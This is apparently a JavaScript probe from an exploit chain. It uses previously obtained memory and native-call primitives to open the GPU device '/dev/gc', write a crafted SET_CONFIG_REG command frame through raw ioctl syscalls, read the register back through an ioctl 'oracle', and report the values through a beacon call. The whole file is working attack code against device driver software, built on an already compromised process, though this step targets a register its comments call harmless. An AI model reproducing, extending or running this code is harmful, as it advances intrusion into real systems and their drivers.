// probe295 — validate corrected SET_CONFIG_REG (0xc0016800) on a harmless
// register: write 0x226e = 0x12345678 via the frame-open, read it back with
// the 0x40108129 oracle. No close, no COPY_DATA, no memory access.
// R0 open
// R1 frame SET_CONFIG_REG(0x226e, 0x12345678)
// R2 0x40108129 read
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131;
const VAL = 0x12345678;
let P = 0, FS = 0, ro = 0, fd = -1, setr = -2, readr = -2, dec = -1, hi = -1, e = -9;
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  FS = malloc(72); ro = malloc(16);
  for (let i = 0; i < 72; i++) write8(FS + i, 0);
  // IB1: NOP,NOP,NOP(1)[forced]
  write32(FS + 0x30, 0x80000000);
  write32(FS + 0x34, 0x80000000);
  write32(FS + 0x38, 0xc0011000);
  write32(FS + 0x3c, 0x00000000);
  // raw3: SET_CONFIG_REG {hdr, offset, value}
  write32(FS + 0x04, 0xc0016800);
  write32(FS + 0x08, 0x0000026e); // 0x226e - 0x2000
  write32(FS + 0x0c, VAL);
  // IB2: NOP(count3) absorbs idx8..10
  write32(FS + 0x10, 0xc0031000);
  write32(FS + 0x14, 0x00000000);
  write32(FS + 0x18, 0x00000000);
  write32(FS + 0x1c, 0x00000000);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, FS], tag: 'set' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) setr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  else { readr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); const a = u64(ro); dec = Number((a >> 8n) & 0xffffffffn); hi = Number((a >> 40n) & 0xffn); }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0); } catch (x) { e = -3; }
  return R + 1 >= 3;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P295', `fd=${fd}|set=${setr}|read=${readr}|r226e=${h(dec)}|r2278=${h(hi)}|want=${h(VAL)}|e${e}`);
}
